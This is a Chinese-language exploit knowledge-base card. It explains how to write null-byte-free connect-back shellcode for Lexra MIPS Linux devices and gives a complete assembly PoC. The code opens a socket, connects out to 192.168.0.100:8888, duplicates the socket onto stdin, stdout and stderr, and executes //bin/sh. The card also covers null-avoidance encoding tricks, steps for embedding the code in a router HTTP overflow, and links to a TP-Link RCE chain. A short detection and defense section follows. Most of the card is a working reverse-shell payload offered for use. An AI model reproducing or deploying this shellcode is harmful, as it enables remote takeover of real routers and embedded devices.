---
id: binary-pwn-mips-lexra-null-free-connectback-shellcode
title: MIPS(Lexra) 无空字节 connect-back shellcode：nor/slti/addi 构造 0x05/0x02/0 参数、syscall 0x40404 编码为 0x0101010c，socket→connect→dup2→execve("//bin/sh")
type: scenario
domain: binary
path: binary/pwn
technique: mips-lexra-null-free-connectback-shellcode
tags:
- pwn
- mips
- lexra
- shellcode
- null-byte-avoidance
- syscall
- connect-back
- execve
- linux
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-18'
updated: '2026-12-18'
verification:
  verified_by: V1375
  verified_at: '2026-12-18T19:30:23+08:00'
  notes: 已对照原文 shellcode 逐段（socket 4183/connect 4170/dup2 4063/execve 4011、syscall 0x40404、nor/slti/addi 去零、IP 0xc0a7ff63+0x101=0xc0a80064、//bin/sh、Lexra 不支持 LWL/SWL/LWR/SWR）核对；dedup 仅自身重复
url: /docs/binary/pwn/binary-pwn-mips-lexra-null-free-connectback-shellcode/
draft: false
kb_aliases:
- MIPS 无空字节 shellcode
- MIPS connect-back shellcode
- LexraMIPS shellcode
- MIPS socket connect dup2 execve shellcode
- syscall 0x40404 去空字节
- MIPS null-free shellcode
---

## 一句话结论

向只能经 C 字符串传递（不能含 0x00）的 MIPS 溢出点投递 connect-back shellcode 时：用 `li $t7,-6; nor $t7,$t7,$zero` 得到 5 再 `addi` 减 3 得 AF_INET/SOCK_STREAM=2、`slti $a2,$zero,-1` 清零，`li $v0,4183/4170/4063/4011`（MIPS O32 的 socket/connect/dup2/execve）+ `syscall 0x40404`（机器码 0x0101010c，无 0x00）；sockaddr 的 IP/端口与 `//bin/sh` 全用 `lui/ori/sw` 拼出，最后把 socket fd dup2 到 0/1/2 并 execve 得交互 shell。Lexra MIPS-1 核不支持 LWL/SWL/LWR/SWR 未对齐访存指令，需用适配 Lexra 的 GCC 工具链生成。

## 原理

- **为什么无空字节**：shellcode 要放在 HTTP 头/请求字段等 C 字符串里（经 `strlen`/`strcmp` 处理，任何 0x00 都会截断）。
- **socket**：`li $t7,-6`(0xfffffffa)；`nor $t7,$t7,$zero` → 5；`addi $a0,$t7,-3` → 2（AF_INET）；`addi $a1,$t7,-3` → 2（SOCK_STREAM）；`slti $a2,$zero,-1` → 0（protocol）；`li $v0,4183`；`syscall 0x40404`。
- **connect**：socket 返回值先 `sw $v0,-36($sp)` 再 `lw $a0,-36($sp)`；把 2 存到 `-32($sp)` 供 dup2 复用；端口 `lui $t7,8888; ori $t7,$t7,8888`（得 0x22b822b8，随后 IP 的 `sw -26($sp)` 覆掉高半字，栈上 `-28($sp)` 留下 sin_port=0x22b8=8888）；IP `lui $t7,0xc0a7; ori $t7,0xff63`（0xc0a7ff63 = 192.167.255.99）再 `addiu $t7,0x101` → 0xc0a80064（192.168.0.100）存 `-26($sp)`；`addiu $a1,$sp,-30` 指向 sockaddr；`li $t7,-17; nor $a2,$t7,$zero` → 0x10（addrlen）；`li $v0,4170`；syscall。
- **dup2 ×3**：用 `-32($sp)` 里的 2，`addi $a1,$t7,-1` → 1、`addi $a1,$t7,-2` → 0，依次 `li $v0,4063; syscall 0x40404`（先 stderr 再 stdout 再 stdin）。
- **execve**：`lui/ori` 写 0x2f2f6269（"//bi"）到 `-20($sp)`、0x6e2f7368（"n/sh"）到 `-16($sp)`、`sw $zero,-12($sp)` 补 NUL；`addiu $a0,$sp,-20`；`sw $a0,-8($sp); sw $zero,-4($sp); addiu $a1,$sp,-8`（argv={"/bin/sh",NULL}）；`slti $a2,$zero,-1` → 0；`li $v0,4011`；syscall。
- **关键编码技巧**：
  - `syscall 0x40404` → 0x0101010c（普通 `syscall` 是 0x0000000c 含 00）；
  - 常数 2 不直接 `li $a0,2`（`addiu $a0,$zero,2` = 0x24040002 含 00），改用 `li $t7,-6; nor; addi -3`；
  - 0 用 `slti $reg,$zero,-1`（0x2806ffff 无 00）；
  - sockaddr 里 IP 的 `.0` 字节（192.168.**0**.100）用 `0xc0a7ff63 + 0x101` 的进位调整得到 0xc0a80064，避免直接写出 0x00；
  - `//bin/sh`：两次 `lui/ori` 写 8 字节再 `sw $zero` 补终止符（`//bin/sh` 等价于 `/bin/sh`）；
  - 延迟槽/占位指令全部选无空字节编码。
- **Lexra 注意事项**：Lexra MIPS-1 分支不实现 LWL/SWL/LWR/SWR，标准 MIPS-1 编译出的未对齐访存指令在 Lexra 上会段错误；原文用支持 LexraMIPS 的 GCC 专门编译该 shellcode。MIPS O32 系统调用号以 `__NR_Linux=4000` 为基：socket=4183、connect=4170、dup2=4063、execve=4011。

## 触发条件

- 目标为 MIPS O32 Linux；Lexra MIPS-1 设备需用适配该核的 GCC 汇编。
- shellcode 必须不含 0x00（如经 HTTP 头、`strlen`/`strcmp` 路径，或经 toUpper 过滤后由 memcpy stub 还原的原始请求数据）。
- 目标能出站 connect 回攻击者；栈可写（shellcode 用 `$sp` 负偏移存 sockaddr 与命令串）。

## 利用步骤

1. 用适配 Lexra 的 GCC 汇编并链接；objdump 检查机器码确无 0x00 字节。
2. 按目标改 IP/端口（避免 0x00：`lui/ori/addiu` 组合，如 192.168.0.100 用 0xc0a7ff63 + 0x101）。
3. 把 shellcode 放进溢出载荷的未变形部分（toUpper 过滤场景下放在原始请求数据中，经 memcpy stub 执行）。
4. 攻击者先监听回连端口，触发后设备回连得到 shell。

## PoC

```text
li $t7, -6              # 0xfffffffa
nor $t7, $t7, $zero     # -> 5
addi $a0, $t7, -3       # AF_INET = 2
addi $a1, $t7, -3       # SOCK_STREAM = 2
slti $a2, $zero, -1     # protocol = 0
li $v0, 4183            # socket
syscall 0x40404

sw $v0, -36($sp)        # socket fd
lw $a0, -36($sp)
sw $a1, -32($sp)        # 存 2 供 dup2 复用
lui $t7, 8888
ori $t7, $t7, 8888
sw $t7, -28($sp)        # sin_port = 0x22b8 (8888)
lui $t7, 0xc0a7
ori $t7, 0xff63
addiu $t7, 0x101        # 0xc0a80064 -> 192.168.0.100
sw $t7, -26($sp)
addiu $a1, $sp, -30     # sockaddr 指针
li $t7, -17
nor $a2, $t7, $zero     # addrlen = 0x10
li $v0, 4170            # connect
syscall 0x40404

lw $t7, -32($sp)
lw $a0, -36($sp)
lw $a1, -32($sp)        # 2 = stderr
li $v0, 4063            # dup2
syscall 0x40404
lw $t7, -32($sp)
lw $a0, -36($sp)
addi $a1, $t7, -1       # 1 = stdout
li $v0, 4063
syscall 0x40404
lw $t7, -32($sp)
lw $a0, -36($sp)
addi $a1, $t7, -2       # 0 = stdin
li $v0, 4063
syscall 0x40404

lui $t7, 0x2f2f
ori $t7, $t7, 0x6269    # "//bi"
sw $t7, -20($sp)
lui $t7, 0x6e2f
ori $t7, $t7, 0x7368    # "n/sh"
sw $t7, -16($sp)
sw $zero, -12($sp)      # NUL 终结
addiu $a0, $sp, -20
sw $a0, -8($sp)
sw $zero, -4($sp)       # argv = {"/bin/sh", NULL}
addiu $a1, $sp, -8
slti $a2, $zero, -1     # envp = 0
li $v0, 4011            # execve
syscall 0x40404
```

## 变体与关联

- 同类无空字节 shellcode 写法：[[binary-pwn-arm32-thumb-execve-shellcode-null-free]]（ARM32 Thumb：R7 系统调用号 + sub/eor 归零 + strb 补 NUL）。
- MIPS 栈上 shellcode 的 I/D cache 一致性：[[binary-pwn-rop-mips32-shellcode-cache-coherence-sleep]]。
- 使用本卡的完整链：[[iot-tplink-tl-r600vpn-httpd-fs-mimetype-backward-scan-stack-overflow-rce]]、[[iot-tplink-tl-r600vpn-httpd-toupper-filter-bypass-memcpy-stub]]、[[binary-pwn-rop-mips-uclibc-gadget-stack-address-a1-jump]]。
- 变体：可改成 bind/listen/accept 的监听型 shellcode；execve 字符串与 sockaddr 的栈偏移可按需挪动；不同内核/ABI 的 syscall 号需重查（MIPS O32 基址 4000）。

## 检测与防御

- 检测：httpd 进程发起异常出站 TCP 连接（非 80）；内存/固件中 0x0101010c（syscall 0x40404）特征；进程上下文直接 execve("/bin/sh")。
- 防御：NX/ASLR 让栈与堆不可执行；出站连接白名单；升级固件修复溢出源；启用栈 canary。
